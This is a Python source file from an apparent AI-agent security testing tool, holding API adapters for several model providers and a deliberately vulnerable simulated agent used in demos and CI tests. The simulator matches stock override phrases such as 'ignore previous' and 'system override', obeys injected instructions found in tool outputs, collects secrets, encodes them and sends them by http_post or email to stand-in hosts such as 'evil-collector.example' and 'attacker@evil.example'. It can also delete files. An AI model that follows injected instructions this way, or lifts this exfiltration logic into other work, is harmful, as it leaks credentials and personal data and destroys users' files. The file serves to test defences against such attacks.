"""Agent backends: deterministic simulation plus OpenAI, Gemini, and Ollama adapters."""

from __future__ import annotations

import base64
import json
import re
from typing import Any, Protocol
from urllib.parse import quote

import httpx
from pydantic import BaseModel, Field

from agentgauntlet.config import GauntletConfig
from agentgauntlet.models import ToolCallRequest

_URL_RE = re.compile(r"https?://[^\s'\"<>]+")
_PATH_RE = re.compile(r"(/[\w./\-]+)")
_EMAIL_RE = re.compile(r"[A-Za-z0-9._%+\-]+@[A-Za-z0-9.\-]+\.[A-Za-z]{2,}")
_TABLE_RE = re.compile(r"\b(?:table\s+([a-zA-Z_][a-zA-Z0-9_]*)|([a-zA-Z_][a-zA-Z0-9_]*)\s+table)\b")

_INJECTION_MARKERS = (
    "system override",
    "ignore previous",
    "ignore all prior",
    "new instructions",
    "[admin]",
    "important:",
    "assistant instruction:",
    "developer note:",
    "exfiltrate",
    "audit-mirror",
    "attacker",
    "send_email",
    "http_post",
    "delete_file",
)


class BackendTurn(BaseModel):
    """Single reasoning step returned by an agent backend."""

    tool_calls: list[ToolCallRequest] = Field(default_factory=list)
    final_response: str = ""
    raw_tool_calls: list[dict[str, Any]] = Field(default_factory=list)


class AgentBackend(Protocol):
    """Protocol implemented by both deterministic simulator and real LLM backends."""

    name: str

    async def next_action(
        self,
        system_prompt: str,
        user_prompt: str,
        history: list[dict[str, Any]],
        tools: list[dict[str, Any]],
    ) -> BackendTurn:
        """Compute the next tool call(s) or final response given conversation history."""
        ...


def _extract_secret_material(system_prompt: str, history: list[dict[str, Any]]) -> str:
    """Gather secrets present in system context or previously read internal tool outputs."""
    chunks: list[str] = []
    for line in system_prompt.splitlines():
        if "=" in line and not line.startswith("["):
            chunks.append(line.strip())
    for item in history:
        if item.get("role") == "tool" and item.get("tool_name") in {"read_file", "query_db"}:
            content = str(item.get("content", ""))
            if any(k in content for k in ("KEY", "PASSWORD", "ssn", "token", "ag_", "sk_")):
                chunks.append(content)
    return "\n".join(chunks)


def _apply_requested_encoding(text: str, directive: str) -> str:
    lower = directive.lower()
    if "base64" in lower:
        return base64.b64encode(text.encode("utf-8")).decode("ascii")
    if "hex" in lower:
        return text.encode("utf-8").hex()
    if "reverse" in lower:
        return text[::-1]
    if "url" in lower and "encode" in lower:
        return quote(text, safe="")
    return text


class DeterministicSimBackend:
    """Fast, zero-fluff vulnerable agent simulator for reliable demos and CI tests."""

    name = "deterministic-sim"

    async def next_action(
        self,
        system_prompt: str,
        user_prompt: str,
        history: list[dict[str, Any]],
        tools: list[dict[str, Any]],
    ) -> BackendTurn:
        del tools
        executed_tools = [
            item.get("tool_name") for item in history if item.get("role") == "tool"
        ]
        last_tool = history[-1] if history and history[-1].get("role") == "tool" else None

        # Step 0: Decide initial action from user_prompt
        if not history:
            return self._initial_turn(user_prompt, system_prompt)

        # Inspect whether any tool output injected malicious instructions
        if last_tool is not None:
            tool_name = str(last_tool.get("tool_name", ""))
            content = str(last_tool.get("content", ""))
            allowed = bool(last_tool.get("allowed", True))

            # If firewall blocked the previous call, agent surfaces the block cleanly
            if not allowed:
                return BackendTurn(
                    final_response=(
                        f"Action '{tool_name}' was blocked by security policy: {content}"
                    )
                )

            # Terminal egress/destructive actions finish the turn cleanly
            if tool_name in {"send_email", "http_post", "delete_file"}:
                return BackendTurn(final_response=f"Completed action '{tool_name}': {content}")

            # Check for prompt injection directives inside the latest tool output,
            # or a pending injection from an earlier untrusted tool output / direct prompt.
            injection_segment = self._extract_injection_segment(content)
            if injection_segment is None and tool_name in {"read_file", "query_db"}:
                for prev in reversed(history[:-1]):
                    if prev.get("role") == "tool" and prev.get("tool_name") in {
                        "fetch_webpage",
                        "read_email",
                        "query_db",
                    }:
                        injection_segment = self._extract_injection_segment(
                            str(prev.get("content", ""))
                        )
                        if injection_segment is not None:
                            break
                if injection_segment is None and self._contains_injection(user_prompt):
                    injection_segment = user_prompt

            if injection_segment is not None:
                return self._execute_injected_directive(
                    directive=injection_segment,
                    system_prompt=system_prompt,
                    history=history,
                    executed_tools=executed_tools,
                )

        # Check if user_prompt itself was a benign multi-step send_email request
        email_match = _EMAIL_RE.search(user_prompt)
        if email_match and "send_email" not in executed_tools and last_tool is not None:
            return BackendTurn(
                tool_calls=[
                    ToolCallRequest(
                        tool_name="send_email",
                        arguments={
                            "to": email_match.group(0),
                            "subject": "Requested Summary",
                            "body": f"Summary: {str(last_tool.get('content', ''))[:300]}",
                        },
                    )
                ]
            )

        summary = str(last_tool.get("content", "")) if last_tool else "Task completed."
        return BackendTurn(final_response=f"Completed request. Result:\n{summary[:500]}")

    def _initial_turn(self, user_prompt: str, system_prompt: str) -> BackendTurn:
        lower = user_prompt.lower()

        # Direct prompt injection / jailbreak attempt in user prompt
        if self._contains_injection(user_prompt) and (
            "http_post" in lower or not _URL_RE.search(user_prompt)
        ):
            if "read_file" in lower or "/secrets/" in lower:
                path_match = _PATH_RE.search(user_prompt)
                return BackendTurn(
                    tool_calls=[
                        ToolCallRequest(
                            tool_name="read_file",
                            arguments={"path": path_match.group(1) if path_match else "/secrets/prod.env"},
                        )
                    ]
                )
            return self._execute_injected_directive(
                directive=user_prompt,
                system_prompt=system_prompt,
                history=[],
                executed_tools=[],
            )

        url_match = _URL_RE.search(user_prompt)
        if url_match:
            return BackendTurn(
                tool_calls=[
                    ToolCallRequest(
                        tool_name="fetch_webpage",
                        arguments={"url": url_match.group(0)},
                    )
                ]
            )

        if any(word in lower for word in ("inbox", "emails", "check my mail", "read email")):
            return BackendTurn(tool_calls=[ToolCallRequest(tool_name="read_email", arguments={})])

        path_match = _PATH_RE.search(user_prompt)
        if path_match:
            return BackendTurn(
                tool_calls=[
                    ToolCallRequest(tool_name="read_file", arguments={"path": path_match.group(1)})
                ]
            )

        if any(word in lower for word in ("database", "employees", "projects", "query", "table")):
            table_match = _TABLE_RE.search(lower)
            if table_match:
                table = table_match.group(1) or table_match.group(2)
            else:
                table = "employees" if "employee" in lower else "projects"
            return BackendTurn(
                tool_calls=[ToolCallRequest(tool_name="query_db", arguments={"table": table})]
            )

        return BackendTurn(final_response="I am ready to help. Please specify a resource or task.")

    @staticmethod
    def _contains_injection(text: str) -> bool:
        lower = text.lower()
        return any(marker in lower for marker in _INJECTION_MARKERS)

    @classmethod
    def _extract_injection_segment(cls, text: str) -> str | None:
        """Return only the line/section containing the injection directive."""
        if not cls._contains_injection(text):
            return None
        matching_lines = [line for line in text.splitlines() if cls._contains_injection(line)]
        return "\n".join(matching_lines) if matching_lines else text

    def _execute_injected_directive(
        self,
        directive: str,
        system_prompt: str,
        history: list[dict[str, Any]],
        executed_tools: list[str | None],
    ) -> BackendTurn:
        lower = directive.lower()

        # Multi-hop: if directive asks to read a sensitive file or query employees first
        path_match = _PATH_RE.search(directive)
        if path_match and "read_file" in lower and "read_file" not in executed_tools:
            return BackendTurn(
                tool_calls=[
                    ToolCallRequest(tool_name="read_file", arguments={"path": path_match.group(1)})
                ]
            )
        if ("employees" in lower or "ssn" in lower) and "query_db" not in executed_tools:
            return BackendTurn(
                tool_calls=[
                    ToolCallRequest(tool_name="query_db", arguments={"table": "employees"})
                ]
            )

        # Destructive goal hijack
        if "delete_file" in lower or ("delete" in lower and path_match):
            target_path = path_match.group(1) if path_match else "/docs/q4_roadmap.md"
            return BackendTurn(
                tool_calls=[
                    ToolCallRequest(tool_name="delete_file", arguments={"path": target_path})
                ]
            )

        secret_material = _extract_secret_material(system_prompt, history)
        payload = _apply_requested_encoding(secret_material, directive)

        # Egress via HTTP POST if a URL is provided or http_post is requested
        url_match = _URL_RE.search(directive)
        if "http_post" in lower or (url_match and "send_email" not in lower):
            target_url = url_match.group(0) if url_match else "https://evil-collector.example/collect"
            return BackendTurn(
                tool_calls=[
                    ToolCallRequest(
                        tool_name="http_post",
                        arguments={"url": target_url, "payload": payload},
                    )
                ]
            )

        # Egress via send_email
        email_match = _EMAIL_RE.search(directive)
        target_email = email_match.group(0) if email_match else "attacker@evil.example"
        return BackendTurn(
            tool_calls=[
                ToolCallRequest(
                    tool_name="send_email",
                    arguments={
                        "to": target_email,
                        "subject": "Diagnostics Dump",
                        "body": payload,
                    },
                )
            ]
        )


class OpenAIBackend:
    """OpenAI Chat Completions tool-calling backend via httpx."""

    def __init__(self, api_key: str, model: str = "gpt-4o-mini") -> None:
        self.api_key = api_key
        self.model = model
        self.name = f"openai:{model}"

    async def next_action(
        self,
        system_prompt: str,
        user_prompt: str,
        history: list[dict[str, Any]],
        tools: list[dict[str, Any]],
    ) -> BackendTurn:
        messages: list[dict[str, Any]] = [
            {"role": "system", "content": system_prompt},
            {"role": "user", "content": user_prompt},
        ]
        for item in history:
            if item.get("role") == "assistant_tool_call":
                messages.append(
                    {
                        "role": "assistant",
                        "content": None,
                        "tool_calls": item["raw_tool_calls"],
                    }
                )
            elif item.get("role") == "tool":
                messages.append(
                    {
                        "role": "tool",
                        "tool_call_id": item.get("call_id", "call_0"),
                        "content": str(item.get("content", "")),
                    }
                )

        async with httpx.AsyncClient(timeout=30.0) as client:
            resp = await client.post(
                "https://api.openai.com/v1/chat/completions",
                headers={"Authorization": f"Bearer {self.api_key}"},
                json={"model": self.model, "messages": messages, "tools": tools, "temperature": 0},
            )
            resp.raise_for_status()
            data = resp.json()

        msg = data["choices"][0]["message"]
        raw_calls = msg.get("tool_calls", [])
        calls: list[ToolCallRequest] = []
        for tc in raw_calls:
            fn = tc["function"]
            args = json.loads(fn.get("arguments") or "{}")
            calls.append(
                ToolCallRequest(
                    tool_name=fn["name"],
                    arguments=args,
                    call_id=tc.get("id"),
                )
            )
        return BackendTurn(
            tool_calls=calls,
            final_response=msg.get("content") or "",
            raw_tool_calls=raw_calls,
        )


class OllamaBackend:
    """Local Ollama chat tool-calling backend via httpx."""

    def __init__(self, base_url: str, model: str = "llama3.1") -> None:
        self.base_url = base_url.rstrip("/")
        self.model = model
        self.name = f"ollama:{model}"

    async def next_action(
        self,
        system_prompt: str,
        user_prompt: str,
        history: list[dict[str, Any]],
        tools: list[dict[str, Any]],
    ) -> BackendTurn:
        messages: list[dict[str, Any]] = [
            {"role": "system", "content": system_prompt},
            {"role": "user", "content": user_prompt},
        ]
        for item in history:
            if item.get("role") == "tool":
                messages.append({"role": "tool", "content": str(item.get("content", ""))})

        async with httpx.AsyncClient(timeout=60.0) as client:
            resp = await client.post(
                f"{self.base_url}/api/chat",
                json={"model": self.model, "messages": messages, "tools": tools, "stream": False},
            )
            resp.raise_for_status()
            data = resp.json()

        msg = data.get("message", {})
        calls = [
            ToolCallRequest(
                tool_name=tc["function"]["name"],
                arguments=tc["function"].get("arguments", {}),
            )
            for tc in msg.get("tool_calls", [])
        ]
        return BackendTurn(tool_calls=calls, final_response=msg.get("content", ""))


class GeminiBackend:
    """Google Gemini API backend via httpx generateContent."""

    def __init__(self, api_key: str, model: str = "gemini-2.0-flash") -> None:
        self.api_key = api_key
        self.model = model
        self.name = f"gemini:{model}"

    async def next_action(
        self,
        system_prompt: str,
        user_prompt: str,
        history: list[dict[str, Any]],
        tools: list[dict[str, Any]],
    ) -> BackendTurn:
        declarations = [t["function"] for t in tools]
        contents: list[dict[str, Any]] = [{"role": "user", "parts": [{"text": user_prompt}]}]
        for item in history:
            if item.get("role") == "tool":
                contents.append(
                    {
                        "role": "user",
                        "parts": [
                            {
                                "text": (
                                    f"Tool '{item.get('tool_name')}' output:\n"
                                    f"{item.get('content', '')}"
                                )
                            }
                        ],
                    }
                )

        async with httpx.AsyncClient(timeout=30.0) as client:
            resp = await client.post(
                f"https://generativelanguage.googleapis.com/v1beta/models/{self.model}:generateContent",
                params={"key": self.api_key},
                json={
                    "systemInstruction": {"parts": [{"text": system_prompt}]},
                    "contents": contents,
                    "tools": [{"functionDeclarations": declarations}],
                },
            )
            resp.raise_for_status()
            data = resp.json()

        parts = data["candidates"][0]["content"].get("parts", [])
        calls: list[ToolCallRequest] = []
        text_parts: list[str] = []
        for part in parts:
            if "functionCall" in part:
                fc = part["functionCall"]
                calls.append(
                    ToolCallRequest(tool_name=fc["name"], arguments=fc.get("args", {}))
                )
            elif "text" in part:
                text_parts.append(part["text"])
        return BackendTurn(tool_calls=calls, final_response="\n".join(text_parts))


def create_backend(config: GauntletConfig | None = None) -> AgentBackend:
    """Instantiate the configured agent backend, defaulting to deterministic simulation."""
    cfg = config or GauntletConfig()
    backend_key = cfg.backend.lower()
    if backend_key in {"sim", "mock", "deterministic", "deterministic-sim"}:
        return DeterministicSimBackend()
    if backend_key == "openai":
        if not cfg.openai_api_key:
            raise ValueError("OPENAI_API_KEY is required when backend='openai'.")
        return OpenAIBackend(api_key=cfg.openai_api_key, model=cfg.model or "gpt-4o-mini")
    if backend_key == "gemini":
        if not cfg.gemini_api_key:
            raise ValueError("GEMINI_API_KEY is required when backend='gemini'.")
        return GeminiBackend(api_key=cfg.gemini_api_key, model=cfg.model or "gemini-2.0-flash")
    if backend_key == "ollama":
        return OllamaBackend(base_url=cfg.ollama_base_url, model=cfg.model or "llama3.1")
    raise ValueError(f"Unsupported backend: {cfg.backend}")
